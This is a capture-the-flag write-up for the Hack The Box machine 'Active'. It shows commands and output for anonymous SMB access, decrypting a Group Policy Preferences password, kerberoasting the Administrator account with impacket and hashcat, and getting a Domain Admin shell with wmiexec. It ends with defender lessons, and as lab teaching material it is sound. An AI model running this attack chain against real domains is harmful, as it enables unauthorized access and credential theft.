---
aliases: ["/writeups/htb-active/"]
title: "HTB — Active"
date: 2026-11-18
side: "red"
summary: "Anonymous SMB exposes a legacy Group Policy Preferences file whose AES-encrypted password Microsoft's own public key decrypts, and the recovered service account kerberoasts the Administrator SPN straight to Domain Admin."
tags: ["htb-machine", "active-directory", "gpp-password", "kerberoasting", "smb"]
---
**Box:** Active &nbsp;·&nbsp; **OS:** Windows (AD / `active.htb`) &nbsp;·&nbsp; **Difficulty:** Easy &nbsp;·&nbsp; **IP:** 10.129.29.205

{{< figure src="solved.png" alt="HTB solved badge for Active" class="solved-badge" >}}

Active is a two-move classic that still teaches the right lessons: anonymous SMB leads to a Group Policy Preferences password that Microsoft encrypted with a key they later published, and the service account it hands you has a Service Principal Name on the *Administrator* account — a kerberoast straight to Domain Admin.

## Core techniques

| Technique | Purpose |
| --- | --- |
| SMB anonymous login | Reach the `Replication` share |
| GPP password abuse | Recover a service account password from legacy Group Policy |
| Authenticated share enumeration | Find the `Users` share for the user flag |
| Kerberoasting | Crack the SPN on `Administrator` |
| Pass-the-credential | Full Domain Admin access |

## Recon

```bash
sudo nmap -sV -sC 10.129.29.205
```

A Server 2008 R2 domain controller for `active.htb`: DNS, Kerberos, LDAP, SMB. SMB signing is required. Nothing web-facing — this is a pure AD box.

## Enumeration — anonymous SMB → GPP password

The `Replication` share allows anonymous login:

```bash
smbclient -L //10.129.29.205 -N
# Replication   Disk
smbclient -N //10.129.29.205/Replication
```

Walking the SYSVOL copy inside it leads to a Group Policy Preferences `Groups.xml`:

```text
active.htb\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}\MACHINE\Preferences\Groups\Groups.xml
```

```bash
smb: \...\Groups\> get Groups.xml
```

`Groups.xml` contains a service account and an AES-encrypted password:

```text
userName : active.htb\SVC_TGS
cpassword: edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ
```

Microsoft encrypted GPP passwords with a **hardcoded AES-256 key that was publicly disclosed in 2012**, so "encrypted" here means "reversible by anyone":

```bash
gpp-decrypt "edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
# GPPstillStandingStrong2k18
```

### User flag

The credentials validate, and `SVC_TGS` can read the `Users` share:

```bash
nxc smb 10.129.29.205 -u SVC_TGS -p 'GPPstillStandingStrong2k18'
# [+] active.htb\SVC_TGS:GPPstillStandingStrong2k18
smbclient //10.129.29.205/Users -U SVC_TGS%GPPstillStandingStrong2k18
smb: \SVC_TGS\Desktop\> get user.txt
```

## Root — Kerberoasting the Administrator SPN

> **Kerberoasting** targets accounts with a Service Principal Name. Any authenticated user can request a service ticket (TGS) for that SPN, and the ticket is encrypted with the NTLM hash of the service account's password — so it can be requested, taken offline, and cracked.

Enumerating SPNs with the `SVC_TGS` credentials shows the `Administrator` account itself has one:

```bash
impacket-GetUserSPNs active.htb/SVC_TGS:'GPPstillStandingStrong2k18' -dc-ip 10.129.29.205
```

```text
ServicePrincipalName  Name           MemberOf
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,...
```

Request the ticket and crack it:

```bash
impacket-GetUserSPNs active.htb/SVC_TGS:'GPPstillStandingStrong2k18' \
  -dc-ip 10.129.29.205 -request > kerberoast.hash
hashcat -m 13100 kerberoast.hash /usr/share/wordlists/rockyou.txt
# $krb5tgs$23$*Administrator$ACTIVE.HTB$... : Ticketmaster1968
```

That's the Domain Admin password. Drop into a shell and read root:

```bash
impacket-wmiexec active.htb/Administrator:'Ticketmaster1968'@10.129.29.205
C:\>whoami
# active\administrator
C:\Users\Administrator\Desktop>type root.txt
# 53ed3***************************
```

## What a defender should have caught

- **Group Policy Preferences passwords, at all.** The AES key that protects `cpassword` has been public since 2012; MS14-025 removed the ability to create new ones, but legacy `Groups.xml` files linger in SYSVOL. Sweep SYSVOL for `cpassword` and purge every hit — each one is a plaintext credential readable by any domain user (and here, anonymously).
- **Anonymous access to replication shares.** `Replication`/SYSVOL exposed to null sessions hands that file to an unauthenticated attacker. Lock down anonymous SMB and audit share ACLs.
- **An SPN on a privileged account.** `Administrator` carrying a Service Principal Name makes Domain Admin directly kerberoastable. Privileged accounts should never hold SPNs; where a service identity is unavoidable, use a group-managed service account (gMSA) with a long, random password.
- **A weak, crackable service password.** `Ticketmaster1968` falls to rockyou in seconds. Service-account passwords should be 25+ random characters so an offline kerberoast is infeasible — and kerberoast requests (lots of TGS-REQs for RC4-encrypted tickets) are themselves detectable.
